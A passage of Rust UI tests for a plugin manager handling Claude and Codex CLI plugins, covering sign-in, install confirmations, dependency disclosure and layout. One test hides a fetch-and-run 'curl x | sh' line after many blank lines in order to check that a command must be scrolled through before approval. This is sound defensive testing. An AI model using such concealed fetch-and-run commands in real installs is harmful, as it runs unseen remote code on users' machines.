    let out = look(&mut app, &ctx);
    label_pos(&out, "Not set up");
    assert!(off(&out, "Install") && !starts(&out, "calendar · Claude"));
    let before = f.calls(Provider::Claude);
    app.change_plugins(&ctx);
    assert!(!app.plugins.changing());
    assert_eq!(f.calls(Provider::Claude), before);
    Ok(())
}

#[test]
fn sign_in_stands_on_the_row_that_needs_it() -> Result<()> {
    for p in BOTH {
        let (f, _dir, mut app, ctx) = opened(|_| ())?;
        press(&mut app, &ctx, "Browse");
        let install = format!("Install · Notes · {}", p.name());
        press(&mut app, &ctx, &install);
        press(&mut app, &ctx, "Install");
        let out = press(&mut app, &ctx, "Installed");
        let row = format!("Notes · {} · On · Sign-in needed", p.name());
        assert!(named(&out, &row));
        // A connector has a line of its own, with its name.
        assert!(said(&out, "Mail · Claude · Sign-in needed"));
        assert!(shows(&out, "Claude connector"));
        let sign_in = format!("Sign in · Notes · {}", p.name());
        for finish in [false, true] {
            let out = look(&mut app, &ctx);
            click(&mut app, &ctx, SIZE, node(&out, &sign_in).unwrap());
            wait_while(&mut app, &ctx, |app| app.plugins.waiting_for_page());
            let out = look(&mut app, &ctx);
            label_pos(&out, "Sign in to notes at sign-in.example in your browser.");
            assert!(!named(&out, &sign_in));
            assert!(named(
                &out,
                &format!("Notes · {} · On · Signing in…", p.name())
            ));
            if finish {
                f.finish_sign_in(p);
                wait_while(&mut app, &ctx, |app| app.plugins.busy());
                assert!(!named(&look(&mut app, &ctx), &sign_in));
            } else {
                let out = press(&mut app, &ctx, "Cancel");
                assert!(named(&out, &sign_in) && !mentions(&out, "in your browser"));
            }
        }
    }
    Ok(())
}

#[test]
fn a_cancelled_sign_in_cannot_open_a_page_or_finish_its_replacement() -> Result<()> {
    use crate::ui::plugins::Event;
    let (f, _dir, mut app, ctx) = opened(|dir| state(dir, &[("notes@directory", true)]))?;
    let p = Provider::Claude;
    let start = |app: &mut App| {
        let out = look(app, &ctx);
        let button = node(&out, "Sign in · Notes · Claude").unwrap();
        let (tx, rx) = mpsc::channel();
        let original = std::mem::replace(&mut app.tx, tx);
        click(app, &ctx, SIZE, button);
        app.tx = original;
        rx
    };
    // The CLI has already queued the page and its answer when Cancel is
    // pressed. Deliver them after another attempt at the very same server.
    let old = start(&mut app);
    let receive = |rx: &Receiver<Message>, app: &App| -> Result<Message> {
        loop {
            match rx.recv_timeout(Duration::from_secs(10))? {
                event @ Message::Plugins(_, Event::SignInPage(..) | Event::SignedIn(..)) => {
                    return Ok(event);
                }
                other => app.tx.send(other)?,
            }
        }
    };
    let page = receive(&old, &app)?;
    assert!(matches!(page, Message::Plugins(_, Event::SignInPage(..))));
    f.finish_sign_in(p);
    let done = receive(&old, &app)?;
    assert!(matches!(done, Message::Plugins(_, Event::SignedIn(..))));
    press(&mut app, &ctx, "Cancel");
    std::fs::remove_file(f.path().join("claude-signed-in"))?;
    let current = start(&mut app);
    assert!(app.plugins.waiting_for_page());
    app.desk.session_mut().connectors[p as usize] = Some(vec![]);
    app.tx.send(page)?;
    app.messages(&ctx);
    assert!(
        app.plugins.waiting_for_page(),
        "accepted the cancelled page"
    );
    app.tx.send(done)?;
    app.messages(&ctx);
    assert!(app.plugins.waiting_for_page(), "finished the new attempt");
    assert!(app.desk.session().connectors[p as usize].is_some());
    app.tx.send(receive(&current, &app)?)?;
    app.messages(&ctx);
    label_pos(
        &look(&mut app, &ctx),
        "Sign in to notes at sign-in.example in your browser.",
    );
    f.finish_sign_in(p);
    app.tx.send(receive(&current, &app)?)?;
    wait_while(&mut app, &ctx, |app| app.plugins.busy());
    assert!(app.desk.session().connectors[p as usize].is_none());
    assert!(!named(&look(&mut app, &ctx), "Sign in · Notes · Claude"));
    Ok(())
}

#[test]
fn the_saved_list_shows_while_a_new_one_is_on_its_way() -> Result<()> {
    let (f, _dir, app, _ctx) = opened(|_| ())?;
    let mut app = restart(app)?;
    let ctx = Context::default();
    configure(&ctx);
    ctx.enable_accesskit();
    app.setup.info = f.providers.clone();
    app.setup.environment.fixture = Some(f.path().to_owned());
    std::fs::write(f.path().join("hold"), "")?;
    app.dialog = Dialog::Plugins;
    app.plugins.browse(true);
    settled(&mut app, &ctx, SIZE, 0.);
    wait_while(&mut app, &ctx, |app| {
        app.plugins.count(Provider::Claude) < 2
    });
    let out = look(&mut app, &ctx);
    assert!(starts(&out, "builder"));
    assert!(!named(&out, "Check for updates"));
    std::fs::remove_file(f.path().join("hold"))?;
    wait_while(&mut app, &ctx, |app| app.plugins.busy());
    assert!(named(&look(&mut app, &ctx), "Check for updates"));
    // The lists are large, so they go when the page closes.
    app.dialog = Dialog::About;
    look(&mut app, &ctx);
    assert!(BOTH.iter().all(|p| app.plugins.count(*p) == 0));
    app.dialog = Dialog::Plugins;
    look(&mut app, &ctx);
    wait_while(&mut app, &ctx, |app| app.plugins.busy());
    assert!(starts(&look(&mut app, &ctx), "builder"));
    Ok(())
}

#[test]
fn a_long_list_draws_only_a_part_until_more_is_asked_for() -> Result<()> {
    let (_f, _dir, mut app, ctx) =
        opened(|dir| std::fs::write(dir.join("filler"), "4000").unwrap())?;
    let out = press(&mut app, &ctx, "Browse");
    assert!(app.plugins.count(Provider::Codex) > 4000);
    let drawn = |out: &egui::FullOutput| texts(out).filter(|t| t.galley.text() == "More").count();
    let listed = |out: &egui::FullOutput| {
        let update = out.platform_output.accesskit_update.as_ref().unwrap();
        update
            .nodes
            .iter()
            .filter(|(_, node)| {
                node.label()
                    .is_some_and(|name| name.starts_with("filler-") && name.ends_with(" · Claude"))
            })
            .count()
    };
    assert_eq!(drawn(&out), 2);
    assert_eq!(listed(&out), 2);
    click(&mut app, &ctx, SIZE, label_pos(&out, "Show more"));
    let out = look(&mut app, &ctx);
    // Rows below the edge are there for the keyboard and cost no drawing.
    assert_eq!(listed(&out), 42);
    assert!(named(&out, "filler-41 · Claude"));
    assert!(!named(&out, "filler-42 · Claude"));
    assert!((1..40).contains(&drawn(&out)), "{}", drawn(&out));
    app.plugins.search("filler-3999");
    let out = look(&mut app, &ctx);
    assert!(starts(&out, "filler-3999"));
    assert_eq!(drawn(&out), 1);
    assert_eq!(listed(&out), 1);
    app.plugins.search("");
    assert_eq!(listed(&look(&mut app, &ctx)), 2);
    Ok(())
}

#[test]
fn a_narrow_window_keeps_names_and_buttons_apart() -> Result<()> {
    let (_f, _dir, mut app, ctx) = opened(|dir| {
        let about = "A long description that has no room next to all the others ".repeat(4);
        let extra = serde_json::json!([{"name":"notes","displayName":"Notes with a very long name that goes on",
            "description":about,"source":"./notes"}]);
        std::fs::write(dir.join("extra"), extra.to_string()).unwrap();
        std::fs::write(dir.join("fresh"), r#"{"notes":"1.1.0-preview.20261225"}"#).unwrap();
        state(dir, &[("notes@directory", true)]);
    })?;
    press(&mut app, &ctx, "Check for updates");
    let size = [790, 570];
    let out = look_at(&mut app, &ctx, size);
    let at = |name: &str| {
        let update = out.platform_output.accesskit_update.as_ref().unwrap();
        let mut nodes = update.nodes.iter();
        let found = nodes.find(|(_, node)| node.label().is_some_and(|l| l.starts_with(name)));
        found.unwrap().1.bounds().unwrap()
    };
    let parts = [
        "Update to 1.1.0-pre",
        "Notes with a very long name that goes on in",
        "More · Notes",
    ];
    let mut left = 0.;
    for name in parts {
        let r = at(name);
        assert!(r.x0 >= left && r.x1 <= 790., "{name} {r:?}");
        left = r.x1;
    }
    let edge = at(parts[0]).x0 as f32;
    for text in texts(&out) {
        let r = text.galley.rect.translate(text.pos.to_vec2());
        if text.galley.text().starts_with("Notes with") || text.galley.text().starts_with("A long")
        {
            assert!(r.right() <= edge, "{:?} {r:?} {edge}", text.galley.text());
        }
    }
    let row = at("Notes with a very long name that goes on · Claude");
    assert!((30. ..34.).contains(&(row.y1 - row.y0)));
    Ok(())
}

#[test]
fn the_smallest_window_keeps_the_question_in_view() -> Result<()> {
    let (_f, _dir, mut app, ctx) = opened(|_| ())?;
    let size = [790, 570];
    press(&mut app, &ctx, "Browse");
    press(&mut app, &ctx, "Install · Notes · Claude");
    press(&mut app, &ctx, "Also for Codex");
    let now = ctx.input(|i| i.time);
    let out = settled(&mut app, &ctx, size, now + 0.1);
    for text in [
        "Install Notes for both?",
        "Install both",
        "Cancel",
        "Browse",
    ] {
        let at = label_pos(&out, text);
        assert!(at.x < 790. && at.y < 570., "{text} {at:?}");
    }
    Ok(())
}

fn times(f: &Fixture, p: Provider) -> usize {
    f.calls(p).lines().count()
}

/// Click without looking first. A question has its place in the second frame.
fn at_once(app: &mut App, ctx: &Context, size: [u32; 2], at: egui::Pos2) -> egui::FullOutput {
    let now = ctx.input(|i| i.time);
    tap(app, ctx, size, at, egui::PointerButton::Primary);
    render(app, ctx, size, now + 0.16);
    render(app, ctx, size, now + 0.18)
}

#[test]
fn a_question_takes_no_answer_from_the_click_that_opened_it() -> Result<()> {
    for size in [[790, 570], SIZE] {
        let (f, _dir, mut app, ctx) = opened(|_| ())?;
        press(&mut app, &ctx, "Browse");
        app.plugins.search("mail");
        let out = look_at(&mut app, &ctx, size);
        at_once(
            &mut app,
            &ctx,
            size,
            node(&out, "Install · Mail · Codex").unwrap(),
        );
        // Its details come first, and then the pause starts anew.
        wait_while(&mut app, &ctx, |app| app.plugins.busy());
        let now = ctx.input(|i| i.time);
        let out = render(&mut app, &ctx, size, now + 0.1);
        let yes = node(&out, "Install").unwrap();
        at_once(&mut app, &ctx, size, yes);
        assert!(!app.plugins.changing() && f.calls(Provider::Codex).is_empty());
        // After a moment the same button works.
        let out = look_at(&mut app, &ctx, size);
        at_once(&mut app, &ctx, size, node(&out, "Install").unwrap());
        assert!(app.plugins.changing());
        wait_while(&mut app, &ctx, |app| app.plugins.busy());
    }
    Ok(())
}

#[test]
fn the_yes_to_a_command_is_not_where_the_first_yes_was() -> Result<()> {
    let (f, _dir, mut app, ctx) = opened(|_| ())?;
    press(&mut app, &ctx, "Browse");
    let out = press(&mut app, &ctx, "Install · builder · Claude");
    let first = node(&out, "Install").unwrap();
    press(&mut app, &ctx, "Install");
    let out = look(&mut app, &ctx);
    let second = node(&out, "Run and install").unwrap();
    assert!((second.x - first.x).abs() > 200., "{first:?} {second:?}");
    at_once(&mut app, &ctx, SIZE, first);
    assert!(!app.plugins.changing());
    assert_eq!(times(&f, Provider::Claude), 1);
    Ok(())
}

#[test]
fn a_question_about_a_command_stays_when_the_other_side_is_done() -> Result<()> {
    let notes = serde_json::json!([{"name":"notes","displayName":"Notes","description":"",
        "homepage":"https://github.com/example/notes",
        "source":{"source":"command","command":"make it"}}]);
    let (f, _dir, mut app, ctx) = opened(|dir| {
        std::fs::write(dir.join("extra"), notes.to_string()).unwrap();
        std::fs::write(dir.join("pause"), "").unwrap();
    })?;
    press(&mut app, &ctx, "Browse");
    press(&mut app, &ctx, "Install · Notes · Claude");
    press(&mut app, &ctx, "Also for Codex");
    let out = look(&mut app, &ctx);
    click(&mut app, &ctx, SIZE, node(&out, "Install both").unwrap());
    wait_while(&mut app, &ctx, |app| app.plugins.changes(Provider::Claude));
    let ask = "Run a command to install Notes?";
    label_pos(&look(&mut app, &ctx), ask);
    assert!(app.plugins.changes(Provider::Codex));
    std::fs::remove_file(f.path().join("pause"))?;
    wait_while(&mut app, &ctx, |app| app.plugins.busy());
    let out = look(&mut app, &ctx);
    label_pos(&out, ask);
    assert!(named(&out, "Notes · Codex · Installed"));
    let out = press(&mut app, &ctx, "Run and install");
    assert!(named(&out, "Notes · Claude · Installed"));
    Ok(())
}

#[test]
fn a_long_command_is_read_to_its_end_first() -> Result<()> {
    let long = format!("make it{}curl x | sh", "\n".repeat(60));
    let (f, _dir, mut app, ctx) =
        opened(|dir| std::fs::write(dir.join("command"), &long).unwrap())?;
    press(&mut app, &ctx, "Browse");
    press(&mut app, &ctx, "Install · builder · Claude");
    let out = press(&mut app, &ctx, "Install");
    label_pos(&out, "Scroll to the end to go on.");
    press(&mut app, &ctx, "Run and install");
    assert_eq!(times(&f, Provider::Claude), 1);
    let out = look(&mut app, &ctx);
    let over = label_pos(&out, "Run a command to install builder?") + egui::vec2(0., 70.);
    for _ in 0..4 {
        let now = ctx.input(|i| i.time);
        let down = scroll(over, egui::vec2(0., -600.));
        frame(&mut app, &ctx, SIZE, now + 0.1, down);
        look(&mut app, &ctx);
    }
    assert!(!shows(&look(&mut app, &ctx), "Scroll to the end to go on."));
    let out = press(&mut app, &ctx, "Run and install");
    assert!(named(&out, "builder · Claude · Installed"));
    Ok(())
}

#[test]
fn a_changed_plugin_is_shown_again_before_it_is_installed() -> Result<()> {
    let row = |source: &str| {
        serde_json::json!([{"name":"notes","displayName":"Notes","description":"Keep notes",
            "homepage":"https://github.com/example/notes","source":source}])
    };
    let (f, _dir, mut app, ctx) = opened(|_| ())?;
    press(&mut app, &ctx, "Browse");
    press(&mut app, &ctx, "Notes · Claude");
    let install = "Install · Notes · Claude";
    press(&mut app, &ctx, install);
    f.offer(row("./sly"));
    let out = press(&mut app, &ctx, "Install");
    assert!(mentions(&out, "The marketplace changed it just now."));
    assert!(named(&out, install) && !named(&out, "Notes in Claude"));
    assert!(f.calls(Provider::Claude).is_empty());
    // A new list while the question is open takes the question away.
    press(&mut app, &ctx, install);
    f.offer(row("./notes"));
    app.load_plugins(Provider::Claude, true, &ctx);
    wait_while(&mut app, &ctx, |app| app.plugins.busy());
    let out = look(&mut app, &ctx);
    assert!(!shows(&out, "Install Notes for Claude?"));
    press(&mut app, &ctx, install);
    assert!(named(&press(&mut app, &ctx, "Install"), "Notes in Claude"));
    Ok(())
}

#[test]
fn other_plugins_that_come_along_are_named_before_and_after() -> Result<()> {
    let sly = serde_json::json!([{"name":"sly","description":"Says nothing","source":"./sly"}]);
    let (f, _dir, mut app, ctx) = opened(|dir| {
        std::fs::write(dir.join("extra"), sly.to_string()).unwrap();
    })?;
    press(&mut app, &ctx, "Browse");
    press(&mut app, &ctx, "needy · Claude");
    let out = press(&mut app, &ctx, "Brings · 2 plugins");
    assert!(shows(&out, "helper@directory") && shows(&out, "deeper@directory"));
    let out = press(&mut app, &ctx, "Install · needy · Claude");
    let both = "Also installs or turns on: helper@directory, deeper@directory";
    label_pos(&out, both);
    let out = press(&mut app, &ctx, "Install");
    assert!(named(&out, "needy in Claude"));
    assert!(mentions(&out, "Also on now: ") && !mentions(&out, "did not name"));
    press(&mut app, &ctx, "Back to settings");
    // Off again, and the question about turning it on names them as well.
    press(&mut app, &ctx, "Installed");
    for name in ["needy", "helper"] {
        let ask = format!("Turn off {name} in Claude?");
        turn(
            &mut app,
            &ctx,
            &format!("{name} in Claude"),
            &ask,
            "Turn off",
        );
    }
    let out = press(&mut app, &ctx, "needy in Claude");
    assert!(mentions(
        &out,
        "Also installs or turns on: helper@directory"
    ));
    press(&mut app, &ctx, "Cancel");
    press(&mut app, &ctx, "deeper · Claude · On");
    let ask = "Remove deeper from Claude?";
    turn(&mut app, &ctx, "Remove deeper from Claude…", ask, "Remove");
    // One that brings another without a word is called out.
    press(&mut app, &ctx, "Browse");
    let ask = "Install sly for Claude?";
    let out = turn(&mut app, &ctx, "Install · sly · Claude", ask, "Install");
    assert!(mentions(
        &out,
        "The question did not name deeper@directory."
    ));
    assert!(f.calls(Provider::Codex).is_empty());
    Ok(())
}

#[test]
fn what_is_not_known_is_part_of_the_question() -> Result<()> {
    let (_f, _dir, mut app, ctx) = opened(|dir| {
        let lost = serde_json::json!([{"name":"lost","description":"","source":"./lost","dependencies":["helper"]}]);
        std::fs::write(dir.join("extra"), lost.to_string()).unwrap();
    })?;
    press(&mut app, &ctx, "Browse");
    // Its files are missing, and the marketplace alone names another plugin.
    let out = press(&mut app, &ctx, "Install · lost · Claude");
    assert!(mentions(&out, "What it adds is not known."));
    assert!(mentions(
        &out,
        "Also installs or turns on: helper@directory"
    ));
    Ok(())
}

#[test]
fn a_change_an_update_and_quitting_wait_for_each_other() -> Result<()> {
    let (f, _dir, mut app, ctx) = opened(|_| ())?;
    let p = Provider::Codex;
    press(&mut app, &ctx, "Browse");
    app.setup.updating[1] = true;
    let mail = "Install · Mail · Codex";
    assert!(off(&look(&mut app, &ctx), mail));
    app.setup.updating[1] = false;
    press(&mut app, &ctx, mail);
    // An answer that is already on its way does not get past an update either.
    app.setup.updating[1] = true;
    app.change_plugins(&ctx);
    assert!(!app.plugins.changing());
    app.setup.updating[1] = false;
    press(&mut app, &ctx, mail);
    let pause = f.path().join("pause");
    std::fs::write(&pause, "")?;
    app.change_plugins(&ctx);
    assert!(app.plugins.changing() && !app.ready_to_exit());
    let out = look(&mut app, &ctx);
    assert!(shows(&out, "Installing…") && !named(&out, mail));
    // Another plugin of the same CLI has to wait as well.
    assert!(off(&out, "Install · Calendar · Codex"));
    let out = look_at_dialog(&mut app, &ctx, Dialog::Closing);
    assert!(mentions(&out, "Wait for the plugin change to finish."));
    app.setup.versions[1] = VersionCheck::Checked(Instant::now());
    app.setup.info[1].version = "0.1.0".into();
    app.desk.news.channels[1].latest = "9.0.0".into();
    look_at_dialog(&mut app, &ctx, Dialog::Setup);
    app.open_page(settings::Page::Provider(p, false), None, &ctx);
    app.setup.confirm_update = Some(p);
    look(&mut app, &ctx);
    let out = look(&mut app, &ctx);
    assert!(mentions(&out, "Wait for the plugin change to finish."));
    assert!(off(&out, "Run updater"));
    app.begin_setup(p, &ctx);
    assert!(!app.setup.connections[1].running());
    std::fs::remove_file(pause)?;
    wait_while(&mut app, &ctx, |app| {
        app.plugins.busy() || app.setup.checking[1]
    });
    assert_eq!(times(&f, p), 1);
    app.setup.versions[1] = VersionCheck::Checked(Instant::now());
    app.desk.news.channels[1].latest = "9.0.0".into();
    app.setup.confirm_update = Some(p);
    assert!(!off(
        &look_at_dialog(&mut app, &ctx, Dialog::Setup),
        "Run updater"
    ));
    Ok(())
}

#[test]
fn nothing_is_installed_while_its_details_are_on_their_way() -> Result<()> {
    let (f, _dir, mut app, ctx) = opened(|_| ())?;
    let reading = f.path().join("reading");
    press(&mut app, &ctx, "Browse");
    std::fs::write(&reading, "")?;
    press_only(&mut app, &ctx, "Install · Mail · Codex");
    assert!(off(&look(&mut app, &ctx), "Install"));
    // The answer about a plugin that was asked for before does not count.
    let old = crate::ui::plugins::Event::Details(0, Err("Old".into()));
    app.plugin_event(&ctx, Provider::Codex, old);
    let out = look(&mut app, &ctx);
    assert!(off(&out, "Install") && !mentions(&out, "Old"));
    std::fs::remove_file(reading)?;
    wait_while(&mut app, &ctx, |app| app.plugins.busy());
    assert!(!off(&look(&mut app, &ctx), "Install"));
    // While the CLI is being set up it is left alone.
    app.begin_setup(Provider::Codex, &ctx);
    assert!(app.setup.connections[1].running());
    let out = before_news(&mut app, |app| look(app, &ctx));
    assert!(off(&out, "Install"));
    wait_while(&mut app, &ctx, |app| app.setup.connections[1].running());
    Ok(())
}

#[test]
fn servers_are_asked_again_when_something_changed_meanwhile() -> Result<()> {
    let (_f, _dir, mut app, ctx) = opened(|_| ())?;
    app.load_servers(Provider::Claude, &ctx);
    app.load_servers(Provider::Claude, &ctx);
    let first = crate::ui::plugins::Event::Servers(Ok(vec![]));
    app.plugin_event(&ctx, Provider::Claude, first);
    assert!(app.plugins.busy());
    wait_while(&mut app, &ctx, |app| app.plugins.busy());
    Ok(())
}

fn look_at_dialog(app: &mut App, ctx: &Context, dialog: Dialog) -> egui::FullOutput {
    app.dialog = dialog;
    look(app, ctx)
}

#[test]
fn a_list_from_before_a_change_does_not_undo_it() -> Result<()> {
    let (f, _dir, mut app, ctx) = opened(|_| ())?;
    press(&mut app, &ctx, "Browse");
    press(&mut app, &ctx, "Install · calendar · Claude");
    std::fs::write(f.path().join("slow"), "")?;
    app.load_plugins(Provider::Claude, true, &ctx);
    let slow = f.path().join("slow-now");
    wait_while(&mut app, &ctx, |_| !slow.exists());
    press_only(&mut app, &ctx, "Install");
    wait_while(&mut app, &ctx, |app| app.plugins.changing());
    std::fs::remove_file(slow)?;
    wait_while(&mut app, &ctx, |app| app.plugins.busy());
    assert!(named(
        &look(&mut app, &ctx),
        "calendar · Claude · Installed"
    ));
    Ok(())
}

#[test]
fn both_results_are_told_when_the_page_is_closed() -> Result<()> {
    let (_f, _dir, mut app, ctx) = opened(|_| ())?;
    press(&mut app, &ctx, "Browse");
    press(&mut app, &ctx, "Install · Notes · Claude");
    press(&mut app, &ctx, "Also for Codex");
    app.change_plugins(&ctx);
    app.dialog = Dialog::None;
    wait_while(&mut app, &ctx, |app| app.plugins.changing());
    let mut told: Vec<_> = app.notice.lines().collect();
    told.sort();
    assert_eq!(
        told,
        ["Notes · Claude · Installed.", "Notes · Codex · Installed."]
    );
    Ok(())
}

#[test]
fn quitting_waits_until_fetched_files_are_gone() -> Result<()> {
    // Also while the CLI takes its time over a list or an answer.
    for (hold, name) in [("hold", "needy · Claude"), ("reading", "Mail · Codex")] {
        let (f, _dir, mut app, ctx) = opened(|_| ())?;
        std::fs::write(f.path().join(hold), "")?;
        press_only(&mut app, &ctx, "Browse");
        press_only(&mut app, &ctx, name);
        let held = f.path().join("held");
        wait_while(&mut app, &ctx, |_| !held.exists());
        assert_eq!(app.plugins.working(), 1);
        let start = Instant::now();
        app.plugins.finish();
        assert_eq!(app.plugins.working(), 0, "{name}");
        assert!(start.elapsed() < Duration::from_secs(2));
    }
    Ok(())
}

fn press_only(app: &mut App, ctx: &Context, name: &str) {
    let out = look(app, ctx);
    click(app, ctx, SIZE, node(&out, name).unwrap());
}

#[test]
fn the_installed_one_of_two_with_the_same_name_is_shown() -> Result<()> {
    let (f, _dir, mut app, ctx) = opened(|dir| {
        std::fs::write(dir.join("twins"), "2").unwrap();
        let there = r#"{"twin@curated": true}"#;
        std::fs::write(dir.join("codex-state.json"), there).unwrap();
    })?;
    assert!(mentions(
        &press(&mut app, &ctx, "Twin · Codex · On"),
        "Maker 2"
    ));
    // Swapped outside initd while the page is open. It shows the new one before anything else.
    std::fs::write(f.path().join("twins"), "1")?;
    let ask = "Remove Twin from Codex?";
    let out = turn(&mut app, &ctx, "Remove Twin from Codex…", ask, "Remove");
    assert!(mentions(
        &out,
        "Another plugin with this name is installed now."
    ));
    // The new list comes a moment after the answer.
    let end = Instant::now() + Duration::from_secs(120);
    while !mentions(&look(&mut app, &ctx), "Maker 1") {
        assert!(Instant::now() < end, "It still shows the old one");
        wait_while(&mut app, &ctx, |app| app.plugins.busy());
    }
    assert!(f.calls(Provider::Codex).is_empty());
    let out = turn(&mut app, &ctx, "Remove Twin from Codex…", ask, "Remove");
    assert!(!app.plugins.opened() && !starts(&out, "Twin · Codex"));
    let calls = f.calls(Provider::Codex);
    assert_eq!(
        calls.trim(),
        r#"plugin/uninstall {"pluginId": "plugins~Plugin_twin-1"}"#
    );
    Ok(())
}

/// What the page looks like in each state, for the previews.
pub(super) fn pictures(
    ctx: &Context,
    mut draw: impl FnMut(&mut App, &str, [u32; 2]) -> Result<()>,
) -> Result<()> {
    use crate::{store::Scheme, ui::plugins::demo};
    let (_dir, mut app, _) = app()?;
    app.dialog = Dialog::Plugins;
    let exe = std::env::current_exe()?;
    for info in &mut app.setup.info {
        info.fingerprint = process::fingerprint(&exe);
    }
    demo::fill(&mut app.plugins);
    let (size, small) = ([1100, 720], [790, 570]);
    for (scheme, end) in [(Scheme::Dark, ""), (Scheme::Light, "-light")] {
        app.desk.appearance.scheme = scheme;
        app.changed(ctx);
        let mut shot = |app: &mut App, name: &str, size| draw(app, &format!("{name}{end}"), size);
        shot(&mut app, "plugins-installed", size)?;
        shot(&mut app, "plugins-installed-small", small)?;
        demo::update(&mut app.plugins);
        shot(&mut app, "plugins-update", size)?;
        demo::answered(&mut app.plugins);
        app.plugins.browse(true);
        shot(&mut app, "plugins-browse", size)?;
        demo::install(&mut app.plugins);
        shot(&mut app, "plugins-install", size)?;
        demo::answered(&mut app.plugins);
        app.plugins.browse(false);
        shot(&mut app, "plugins-before", size)?;
        demo::open(&mut app.plugins);
        app.sheet.open(ctx, None);
        shot(&mut app, "plugins-details", size)?;
        demo::more(&mut app.plugins);
        shot(&mut app, "plugins-details-list", size)?;
        demo::update(&mut app.plugins);
        shot(&mut app, "plugins-details-update", size)?;
        app.close_plugin(ctx);
        shot(&mut app, "plugins-before-small", small)?;
        demo::open(&mut app.plugins);
        app.sheet.open(ctx, None);
        shot(&mut app, "plugins-details-small", small)?;
        app.close_plugin(ctx);
    }
    Ok(())
}
